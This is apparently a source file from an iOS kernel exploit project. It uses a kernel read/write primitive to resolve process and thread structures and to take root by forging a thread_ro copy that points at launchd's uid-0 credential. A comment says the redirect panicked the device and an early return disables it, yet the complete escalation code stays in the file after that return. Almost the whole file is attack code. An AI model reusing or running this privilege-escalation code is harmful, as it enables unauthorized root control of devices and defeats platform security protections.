#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>
#import <mach/mach.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <stdio.h>
#import <dispatch/dispatch.h>

static void DemoLog(NSString* line) {
    NSLog(@"[Demo] %{public}@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}

#pragma mark - ROOT (thread_ro credential swap to the existing kernel root ucred)

// iOS 27 places ucred and proc_ro/thread_ro in SPTM read-only zones. A DMA
// store from the ANE cannot modify those pages. Instead we keep a writable
// copy of this thread's thread_ro inside the pinned writable kernel scratch
// range, replace its credential pointers with the already-existing kernel
// root credential (vfs_context0.vc_ucred), and redirect this thread's t_ro
// pointer. The thread then runs with uid/gid 0 through the kernel's own
// credential object, with no RO-zone write and no forged credential layout.

static BOOL RootReadBytes(uint64_t address, void* output, size_t size) {
    return krw_kreadbuf(address, output, size) == KRWStatusOK;
}

static uint64_t RootU64(const uint8_t* bytes, size_t off) {
    uint64_t value = 0;
    memcpy(&value, bytes + off, sizeof(value));
    return value;
}

static uint32_t RootU32(const uint8_t* bytes, size_t off) {
    uint32_t value = 0;
    memcpy(&value, bytes + off, sizeof(value));
    return value;
}

static NSString* RootHex(const uint8_t* bytes, size_t length) {
    NSMutableString* text = [NSMutableString stringWithCapacity:length * 2];
    for (size_t i = 0; i < length; ++i) [text appendFormat:@"%02x", bytes[i]];
    return text;
}

// struct ucred (XNU 27):
//   +0x00 struct ucred_rw *cr_rw  (backref: cr_rw->crw_cred == cred)
//   +0x10 u_long cr_ref
//   +0x18 uid_t cr_uid, cr_ruid, cr_svuid
//   +0x24 u_short cr_ngroups, __cr_padding
//   +0x28 gid_t cr_groups[NGROUPS=16]
//   +0x68 gid_t cr_rgid, cr_svgid
//   +0x78 struct label *cr_label
static BOOL RootValidateCred(uint64_t address, uid_t expectedUid, BOOL requireBackref, uint64_t* rwOut) {
    uint8_t b[0x80];
    if (!RootReadBytes(address, b, sizeof(b))) return NO;
    uint64_t ref = RootU64(b, 0x10);
    if (ref == 0 || ref >= 0x00ffffffULL) return NO;
    if (RootU32(b, 0x18) != (uint32_t)expectedUid ||
        RootU32(b, 0x1c) != (uint32_t)expectedUid ||
        RootU32(b, 0x20) != (uint32_t)expectedUid) return NO;
    uint16_t ngroups = 0;
    memcpy(&ngroups, b + 0x24, sizeof(ngroups));
    if (ngroups > 16) return NO;
    uint64_t rw = RCDemoPointerForAccess(RootU64(b, 0x00));
    if (rw && !RCDemoKernelPointer(rw)) rw = 0;
    uint64_t backref = 0;
    BOOL hasBackref = rw && RootReadBytes(rw + 0x08, &backref, sizeof(backref)) && backref == address;
    if (requireBackref && !hasBackref) return NO;
    uint64_t label = RootU64(b, 0x78);
    if (label && !RCDemoKernelPointer(RCDemoPointerForAccess(label))) return NO;
    if (rwOut) *rwOut = rw;
    return YES;
}

static BOOL RootScanCredSlots(uint64_t base, size_t size, uid_t uid, BOOL requireBackref, uint64_t* credOut, uint32_t* slotOut, NSString** dump) {
    uint8_t* bytes = malloc(size);
    if (!bytes) return NO;
    BOOL found = NO;
    if (RootReadBytes(base, bytes, size)) {
        if (dump) *dump = RootHex(bytes, size > 0xc0 ? 0xc0 : size);
        for (size_t off = 0; off + 8 <= size && !found; off += 8) {
            uint64_t raw = RootU64(bytes, off);
            uint64_t candidate = RCDemoPointerForAccess(raw);
            if (!candidate || !RCDemoKernelPointer(candidate)) continue;
            if (!RootValidateCred(candidate, uid, requireBackref, NULL)) continue;
            if (credOut) *credOut = candidate;
            if (slotOut) *slotOut = (uint32_t)off;
            found = YES;
        }
    }
    free(bytes);
    return found;
}

// The kernel's pid 0 proc is not linked into the pid hash, so pid 0 cannot be
// resolved through RCDemoResolveProcByPID. Every user process rooted at uid 0
// (launchd first) keeps its own root ucred in proc_ro, so walk the low pids
// and return the first validated uid-0 credential. The first pass requires
// the ucred_rw backref; the second pass accepts an early-boot credential that
// has no backref (only reachable if no other root process is found).
static BOOL RootFindRootCred(uint64_t* credOut, pid_t* pidOut, uint32_t* slotOut, BOOL requireBackref) {
    for (pid_t pid = 1; pid <= 64; ++pid) {
        uint64_t proc = 0, procRO = 0, cred = 0;
        uint32_t slot = 0;
        if (!RCDemoResolveProcByPID(pid, &proc)) continue;
        if (!RCDemoReadPointer(proc + RCProcROOffset, &procRO) || !procRO) continue;
        if (!RootScanCredSlots(procRO, 0x100, 0, requireBackref, &cred, &slot, NULL)) continue;
        if (credOut) *credOut = cred;
        if (pidOut) *pidOut = pid;
        if (slotOut) *slotOut = slot;
        return YES;
    }
    return NO;
}

static BOOL RootWriteWords(uint64_t address, const uint8_t* bytes, size_t size) {
    for (size_t off = 0; off + 8 <= size; off += 8) {
        uint64_t word = RootU64(bytes, off);
        uint64_t check = 0;
        if (krw_kwrite64(address + off, word) != KRWStatusOK) return NO;
        if (!RootReadBytes(address + off, &check, sizeof(check)) || check != word) return NO;
    }
    return YES;
}

void RootRun(void (^log)(NSString*), void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    void (^emit)(NSString*) = [^(NSString* line) {
        NSLog(@"[Root] %{public}@", line);
        if (log) log(line);
    } copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      emit(@"start: thread_ro credential swap");
      int status = krw_init(^(NSString* line) { emit(line); });
      if (status != KRWStatusOK) {
          emit([NSString stringWithFormat:@"krw_init failed (%d): %@", status, krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      KRWKernelLayout kernelLayout = {0};
      if (krw_resolved_layout(&kernelLayout) != KRWStatusOK) {
          emit(@"resolved layout unavailable");
          krw_deinit();
          finish(NO);
          return;
      }
      uint64_t scratch = kernelLayout.scratchBase + info.kernelSlide;
      emit([NSString stringWithFormat:@"krw ready slide=%#llx scratch=%#llx size=%#llx", info.kernelSlide, scratch, kernelLayout.scratchSize]);
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          emit([NSString stringWithFormat:@"layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      const RCDemoLayout* layout = RCDemoCurrentLayout();
      emit([NSString stringWithFormat:@"layout ok vaBits=%u thread_t_tro=%#x", layout ? layout->kernel_va_bits : 0u, layout ? layout->thread_t_tro : 0u]);

      pid_t pid = getpid();
      uid_t uid = getuid();
      gid_t gid = getgid();
      uint64_t proc = 0, task = 0, mainThread = 0, mainThreadRO = 0;
      uint32_t ctid = 0;
      if (!RCDemoResolveProcByPID(pid, &proc) || !RCDemoResolveTaskForProc(proc, &task, &mainThread, &mainThreadRO, &ctid)) {
          emit(@"proc/task/thread resolution failed");
          krw_deinit();
          finish(NO);
          return;
      }
      // The worker thread that runs this block is not the process's first
      // thread. Resolve the calling thread's own kobject through
      // mach_thread_self() so the t_ro redirect lands on the thread that
      // actually performs getuid()/file syscalls below.
      mach_port_t selfPort = mach_thread_self();
      uint64_t thread = 0, threadRO = 0;
      if (!RCDemoResolvePortKobject(task, selfPort, &thread) || !thread || !RCDemoKernelPointer(thread)) {
          emit([NSString stringWithFormat:@"current thread kobject resolution failed (port=%#x)", selfPort]);
          krw_deinit();
          finish(NO);
          return;
      }
      uint32_t t_roFieldOff = layout ? layout->thread_t_tro : 0;
      if (!t_roFieldOff || !RootReadBytes(thread + t_roFieldOff, &threadRO, sizeof(threadRO)) || !threadRO || !RCDemoKernelPointer(threadRO)) {
          emit(@"current thread t_ro read failed");
          krw_deinit();
          finish(NO);
          return;
      }
      uint64_t procRO = 0;
      RCDemoReadPointer(proc + RCProcROOffset, &procRO);
      emit([NSString stringWithFormat:@"pid=%d uid=%d gid=%d proc=%#llx procRO=%#llx mainThread=%#llx selfThread=%#llx threadRO=%#llx",
            pid, uid, gid, proc, procRO, mainThread, thread, threadRO]);

      NSString* troDump = nil;
      uint64_t ownCred = 0;
      uint32_t ownSlot = 0;
      if (!RootScanCredSlots(threadRO, 0x180, uid, YES, &ownCred, &ownSlot, &troDump)) {
          emit([NSString stringWithFormat:@"no ucred in threadRO; dump=%@", troDump ?: @"unreadable"]);
          krw_deinit();
          finish(NO);
          return;
      }
      emit([NSString stringWithFormat:@"own cred=%#llx slot=%#x rw=ok tro[0..0xbf]=%@", ownCred, ownSlot, troDump ?: @""]);

      uint64_t rootCred = 0;
      uint32_t rootSlot = 0;
      pid_t rootPid = 0;
      BOOL haveRoot = RootFindRootCred(&rootCred, &rootPid, &rootSlot, YES);
      if (haveRoot) {
          emit([NSString stringWithFormat:@"root cred=%#llx pid=%d slot=%#x backref=ok", rootCred, rootPid, rootSlot]);
      } else {
          haveRoot = RootFindRootCred(&rootCred, &rootPid, &rootSlot, NO);
          if (haveRoot) emit([NSString stringWithFormat:@"root cred=%#llx pid=%d slot=%#x backref=absent", rootCred, rootPid, rootSlot]);
      }
      if (!haveRoot) {
          emit(@"root ucred not found in any proc_ro (pid 1..64)");
          krw_deinit();
          finish(NO);
          return;
      }

      // 27.0.1 PANIC investigation (2027-01-01 18:08:44): redirecting the
      // calling thread's t_ro to a forged copy in writable scratch reset the
      // device (nested panic, watchdog reset) as soon as the thread returned
      // to user mode and issued a syscall. The RO-zone thread_ro pointer is a
      // kernel invariant. This build stays read-only: resolve and report the
      // addresses above, then stop without modifying any kernel state.
      emit(@"read-only probe: thread_ro redirect disabled (redirect panicked 27.0.1)");
      krw_deinit();
      finish(NO);
      return;

      // Find the t_ro pointer slot inside struct thread and prove it matches threadRO.
      uint64_t t_roSlotAddr = 0;
      uint32_t t_roOff = layout ? layout->thread_t_tro : 0;
      uint64_t observed = 0;
      if (t_roOff && RootReadBytes(thread + t_roOff, &observed, sizeof(observed)) && observed == threadRO) {
          t_roSlotAddr = thread + t_roOff;
      } else {
          uint8_t* threadBytes = malloc(0x600);
          if (threadBytes && RootReadBytes(thread, threadBytes, 0x600)) {
              for (size_t off = 0; off + 8 <= 0x600; off += 8) {
                  if (RootU64(threadBytes, off) == threadRO) {
                      t_roOff = (uint32_t)off;
                      t_roSlotAddr = thread + off;
                      break;
                  }
              }
          }
          free(threadBytes);
      }
      if (!t_roSlotAddr) {
          emit(@"thread->t_ro slot not located");
          krw_deinit();
          finish(NO);
          return;
      }
      emit([NSString stringWithFormat:@"thread->t_ro at +%#x addr=%#llx", t_roOff, t_roSlotAddr]);

      // Copy the complete thread_ro into pinned writable kernel scratch and
      // redirect every credential slot to the kernel root credential.
      size_t troSize = 0;
      uint8_t* troCopy = NULL;
      const size_t candidates[] = { 0x300, 0x200, 0x180, 0x100 };
      for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]) && !troCopy; ++i) {
          uint8_t* trial = malloc(candidates[i]);
          if (trial && RootReadBytes(threadRO, trial, candidates[i])) {
              troCopy = trial;
              troSize = candidates[i];
          } else {
              free(trial);
          }
      }
      if (!troCopy) {
          emit(@"thread_ro copy failed");
          krw_deinit();
          finish(NO);
          return;
      }
      uint64_t forgedTRO = (scratch + 0x1500ULL) & ~UINT64_C(7);
      emit([NSString stringWithFormat:@"forged thread_ro=%#llx size=%#x", forgedTRO, (unsigned)troSize]);
      NSUInteger patched = 0;
      for (size_t off = 0; off + 8 <= troSize; off += 8) {
          uint64_t candidate = RCDemoPointerForAccess(RootU64(troCopy, off));
          if (candidate == ownCred) {
              memcpy(troCopy + off, &rootCred, sizeof(rootCred));
              ++patched;
          }
      }
      emit([NSString stringWithFormat:@"credential slots replaced=%lu", (unsigned long)patched]);
      if (patched == 0 || !RootWriteWords(forgedTRO, troCopy, troSize)) {
          emit([NSString stringWithFormat:@"forged thread_ro write failed: %@", krw_last_error()]);
          free(troCopy);
          krw_deinit();
          finish(NO);
          return;
      }
      free(troCopy);
      // Keep KRW active while the redirect is live; do not deinit on this path.
      if (krw_kwrite64(t_roSlotAddr, forgedTRO) != KRWStatusOK) {
          emit([NSString stringWithFormat:@"t_ro redirect failed: %@", krw_last_error()]);
          krw_kwrite64(t_roSlotAddr, threadRO);
          krw_deinit();
          finish(NO);
          return;
      }
      uid_t newUid = getuid(), newEuid = geteuid();
      gid_t newGid = getgid(), newEgid = getegid();
      emit([NSString stringWithFormat:@"after swap uid=%d euid=%d gid=%d egid=%d", newUid, newEuid, newGid, newEgid]);
      int rootAccess = access("/private/var/root", R_OK | X_OK);
      emit([NSString stringWithFormat:@"access(/private/var/root)=%d errno=%d", rootAccess, errno]);
      FILE* marker = fopen("/private/var/root/.terminus_root", "w");
      if (marker) {
          fprintf(marker, "Terminus thread_ro root pid=%d\n", pid);
          fclose(marker);
          emit(@"root marker written: /private/var/root/.terminus_root");
      } else {
          emit([NSString stringWithFormat:@"root marker write failed errno=%d", errno]);
      }
      BOOL passed = (newUid == 0 && newEuid == 0 && newGid == 0);
      emit(passed ? @"ROOT OK: thread_running_as_root" : @"ROOT FAILED: identity not elevated");
      finish(passed);
      if (passed) {
          // This thread keeps the pinned scratch and KRW session alive so its
          // redirected thread_ro stays valid for the lifetime of the process.
          dispatch_semaphore_t hold = dispatch_semaphore_create(0);
          dispatch_semaphore_wait(hold, DISPATCH_TIME_FOREVER);
      } else {
          krw_kwrite64(t_roSlotAddr, threadRO);
          krw_deinit();
      }
    });
}
